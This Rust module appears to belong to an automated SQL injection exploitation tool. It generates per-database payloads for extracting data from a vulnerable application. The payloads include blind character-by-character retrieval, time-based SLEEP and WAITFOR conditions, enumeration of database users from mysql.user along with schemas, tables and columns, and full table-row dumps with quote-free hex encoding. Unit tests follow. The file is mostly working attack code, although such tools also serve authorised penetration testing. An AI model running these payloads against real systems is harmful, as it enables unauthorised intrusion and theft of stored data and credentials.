//! Per-DBMS SQL dialect: the concrete SQL fragments the extraction engine needs
//! to retrieve data from a confirmed injection point.
//!
//! A [`Dialect`] turns high-level requests (banner, current database, the
//! `n`-th table name, …) into *scalar subquery* SQL strings, and provides the
//! blind-retrieval primitives (`LENGTH`, `ASCII(SUBSTRING(...))`, conditional
//! `SLEEP`). v0.2 implements MySQL/MariaDB fully; other back-ends use a
//! standards-oriented fallback that the DBMS-breadth phase (v0.3) refines.
//!
//! String values passed into SQL (schema/table names in `WHERE` clauses) are
//! hex-encoded via [`Dialect::string_literal`] so they never introduce quotes
//! that would clash with the injection boundary.

use crate::Dbms;

/// A separator used to join a row's columns for a single-request dump. Chosen
/// to be vanishingly unlikely to occur inside real column data (`~|~`).
pub const ROW_SEP: &str = "~|~";
/// Hex encoding of [`ROW_SEP`] for MySQL (`0x7e7c7e`).
const ROW_SEP_HEX: &str = "0x7e7c7e";
/// Placeholder a NULL column becomes in a dump so positions stay aligned.
const NULL_TOKEN: &str = "NULL";
/// Hex of [`NULL_TOKEN`] (`0x4e554c4c`).
const NULL_TOKEN_HEX: &str = "0x4e554c4c";

/// SQL builder bound to one back-end.
#[derive(Debug, Clone, Copy)]
pub struct Dialect {
    pub dbms: Dbms,
}

impl Dialect {
    pub fn for_dbms(dbms: Dbms) -> Self {
        Dialect { dbms }
    }

    fn is_mysql(&self) -> bool {
        matches!(self.dbms, Dbms::MySql)
    }

    // ---- string / identifier encoding -------------------------------------

    /// Encode `s` as a quote-free SQL string literal. MySQL/most back-ends
    /// accept hex byte-string literals (`0x...`); the fallback single-quotes
    /// and doubles embedded quotes.
    pub fn string_literal(&self, s: &str) -> String {
        match self.dbms {
            Dbms::MySql | Dbms::MsSql => {
                if s.is_empty() {
                    // 0x is not a valid empty literal everywhere; use ''.
                    "''".to_string()
                } else {
                    let hex: String = s.bytes().map(|b| format!("{b:02x}")).collect();
                    format!("0x{hex}")
                }
            }
            _ => format!("'{}'", s.replace('\'', "''")),
        }
    }

    /// Quote an identifier (schema/table/column name) for direct use.
    pub fn ident(&self, name: &str) -> String {
        match self.dbms {
            Dbms::MsSql => format!("[{}]", name.replace(']', "]]")),
            Dbms::PostgreSql | Dbms::Oracle | Dbms::Sqlite | Dbms::Firebird => {
                format!("\"{}\"", name.replace('"', "\"\""))
            }
            _ => format!("`{}`", name.replace('`', "``")),
        }
    }

    /// `schema`.`table`, each identifier quoted.
    pub fn qualified(&self, schema: &str, table: &str) -> String {
        format!("{}.{}", self.ident(schema), self.ident(table))
    }

    // ---- blind-retrieval primitives ---------------------------------------

    /// Scalar expression giving the length of `expr` in characters.
    pub fn length(&self, expr: &str) -> String {
        if self.is_mysql() {
            format!("LENGTH(({expr}))")
        } else {
            format!("CHAR_LENGTH(({expr}))")
        }
    }

    /// Scalar expression giving the character code of the `pos`-th (1-based)
    /// character of `expr`.
    pub fn char_code_at(&self, expr: &str, pos: usize) -> String {
        if self.is_mysql() {
            format!("ASCII(SUBSTRING(({expr}),{pos},1))")
        } else {
            format!("ASCII(SUBSTRING(({expr}) FROM {pos} FOR 1))")
        }
    }

    /// A boolean condition that, injected into a time-based point, delays the
    /// response by `secs` seconds only when `cond` is true.
    pub fn cond_sleep(&self, cond: &str, secs: u32) -> String {
        match self.dbms {
            Dbms::PostgreSql => {
                format!(
                    "(CASE WHEN ({cond}) THEN (SELECT {secs} FROM pg_sleep({secs})) ELSE 0 END)"
                )
            }
            Dbms::MsSql => {
                // MSSQL has no inline sleep expression; WAITFOR needs a stacked
                // statement. Best-effort; refined in the DBMS-breadth phase.
                format!("IF(({cond})) WAITFOR DELAY '0:0:{secs}'")
            }
            // MySQL/MariaDB and fallback.
            _ => format!("IF(({cond}),SLEEP({secs}),0)"),
        }
    }

    // ---- scalar info expressions ------------------------------------------

    /// The DBMS version banner.
    pub fn banner(&self) -> String {
        match self.dbms {
            Dbms::MySql => "@@version".to_string(),
            Dbms::PostgreSql => "version()".to_string(),
            Dbms::MsSql => "@@version".to_string(),
            Dbms::Oracle => "(SELECT banner FROM v$version WHERE ROWNUM=1)".to_string(),
            Dbms::Sqlite => "sqlite_version()".to_string(),
            _ => "@@version".to_string(),
        }
    }

    /// The current authenticated user.
    pub fn current_user(&self) -> String {
        match self.dbms {
            Dbms::PostgreSql => "current_user".to_string(),
            Dbms::MsSql => "SYSTEM_USER".to_string(),
            Dbms::Oracle => "(SELECT user FROM dual)".to_string(),
            _ => "CURRENT_USER()".to_string(),
        }
    }

    /// The current/default database (schema).
    pub fn current_db(&self) -> String {
        match self.dbms {
            Dbms::PostgreSql => "current_database()".to_string(),
            Dbms::MsSql => "DB_NAME()".to_string(),
            Dbms::Oracle => "(SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual)".to_string(),
            _ => "DATABASE()".to_string(),
        }
    }

    // ---- enumeration (count + per-row scalar subqueries) ------------------
    //
    // Each `*_count` is a scalar subquery giving the number of rows; each
    // `*_at(offset)` is a scalar subquery giving one value at a 0-based offset.

    pub fn users_count(&self) -> String {
        "(SELECT COUNT(*) FROM (SELECT DISTINCT user FROM mysql.user) q)".to_string()
    }

    pub fn user_at(&self, offset: usize) -> String {
        format!("(SELECT DISTINCT user FROM mysql.user ORDER BY user LIMIT {offset},1)")
    }

    pub fn dbs_count(&self) -> String {
        "(SELECT COUNT(*) FROM information_schema.schemata)".to_string()
    }

    pub fn db_at(&self, offset: usize) -> String {
        format!(
            "(SELECT schema_name FROM information_schema.schemata \
             ORDER BY schema_name LIMIT {offset},1)"
        )
    }

    pub fn tables_count(&self, db: &str) -> String {
        format!(
            "(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema={})",
            self.string_literal(db)
        )
    }

    pub fn table_at(&self, db: &str, offset: usize) -> String {
        format!(
            "(SELECT table_name FROM information_schema.tables WHERE table_schema={} \
             ORDER BY table_name LIMIT {offset},1)",
            self.string_literal(db)
        )
    }

    pub fn columns_count(&self, db: &str, table: &str) -> String {
        format!(
            "(SELECT COUNT(*) FROM information_schema.columns \
             WHERE table_schema={} AND table_name={})",
            self.string_literal(db),
            self.string_literal(table)
        )
    }

    /// Returns `name<space>type` for the `offset`-th column.
    pub fn column_at(&self, db: &str, table: &str, offset: usize) -> String {
        format!(
            "(SELECT CONCAT(column_name,0x20,column_type) FROM information_schema.columns \
             WHERE table_schema={} AND table_name={} ORDER BY ordinal_position LIMIT {offset},1)",
            self.string_literal(db),
            self.string_literal(table)
        )
    }

    pub fn dump_count(&self, db: &str, table: &str) -> String {
        format!("(SELECT COUNT(*) FROM {})", self.qualified(db, table))
    }

    /// Row `offset` of `db.table`, with the given columns concatenated by
    /// [`ROW_SEP`]. NULLs are rendered as the literal `NULL` so positions stay
    /// aligned when the result is split back into fields.
    pub fn dump_row_at(&self, db: &str, table: &str, columns: &[String], offset: usize) -> String {
        let fields: Vec<String> = columns
            .iter()
            .map(|c| format!("IFNULL({},{NULL_TOKEN_HEX})", self.ident(c)))
            .collect();
        format!(
            "(SELECT CONCAT_WS({ROW_SEP_HEX},{}) FROM {} LIMIT {offset},1)",
            fields.join(","),
            self.qualified(db, table)
        )
    }

    /// Wrap a user-supplied SQL query so it can be retrieved as a scalar.
    pub fn as_scalar(&self, query: &str) -> String {
        let q = query.trim().trim_end_matches(';').trim();
        if q.to_ascii_uppercase().starts_with("SELECT") {
            format!("({q})")
        } else {
            q.to_string()
        }
    }
}

/// Split a dumped row produced with [`ROW_SEP`] back into its field values,
/// mapping the NULL sentinel back to [`None`].
pub fn split_row(row: &str, ncols: usize) -> Vec<Option<String>> {
    let mut out: Vec<Option<String>> = row
        .split(ROW_SEP)
        .map(|f| {
            if f == NULL_TOKEN {
                None
            } else {
                Some(f.to_string())
            }
        })
        .collect();
    // Guard against a trailing-empty-field mismatch; pad/truncate to ncols.
    out.resize(ncols, Some(String::new()));
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn hex_string_literal_mysql() {
        let d = Dialect::for_dbms(Dbms::MySql);
        assert_eq!(d.string_literal("abc"), "0x616263");
        assert_eq!(d.string_literal(""), "''");
    }

    #[test]
    fn quoted_literal_fallback() {
        let d = Dialect::for_dbms(Dbms::PostgreSql);
        assert_eq!(d.string_literal("a'b"), "'a''b'");
    }

    #[test]
    fn identifier_quoting() {
        assert_eq!(Dialect::for_dbms(Dbms::MySql).ident("tbl`x"), "`tbl``x`");
        assert_eq!(Dialect::for_dbms(Dbms::MsSql).ident("a]b"), "[a]]b]");
        assert_eq!(
            Dialect::for_dbms(Dbms::PostgreSql).ident("a\"b"),
            "\"a\"\"b\""
        );
    }

    #[test]
    fn blind_primitives_mysql() {
        let d = Dialect::for_dbms(Dbms::MySql);
        assert_eq!(d.length("DATABASE()"), "LENGTH((DATABASE()))");
        assert_eq!(
            d.char_code_at("DATABASE()", 3),
            "ASCII(SUBSTRING((DATABASE()),3,1))"
        );
        assert_eq!(d.cond_sleep("1=1", 5), "IF((1=1),SLEEP(5),0)");
    }

    #[test]
    fn enumeration_queries_interpolate() {
        let d = Dialect::for_dbms(Dbms::MySql);
        assert!(d.table_at("shop", 2).contains("table_schema=0x73686f70"));
        assert!(d.table_at("shop", 2).contains("LIMIT 2,1"));
        let dump = d.dump_row_at("shop", "users", &["id".into(), "name".into()], 0);
        assert!(dump.contains("CONCAT_WS(0x7e7c7e,IFNULL(`id`"));
        assert!(dump.contains("FROM `shop`.`users`"));
    }

    #[test]
    fn split_row_handles_nulls_and_width() {
        let v = split_row("1~|~alice~|~NULL", 3);
        assert_eq!(v, vec![Some("1".into()), Some("alice".into()), None]);
        // Under-wide rows are padded.
        assert_eq!(
            split_row("x", 2),
            vec![Some("x".into()), Some(String::new())]
        );
    }

    #[test]
    fn as_scalar_wraps_select_only() {
        let d = Dialect::for_dbms(Dbms::MySql);
        assert_eq!(d.as_scalar("SELECT 1;"), "(SELECT 1)");
        assert_eq!(d.as_scalar("@@version"), "@@version");
    }
}
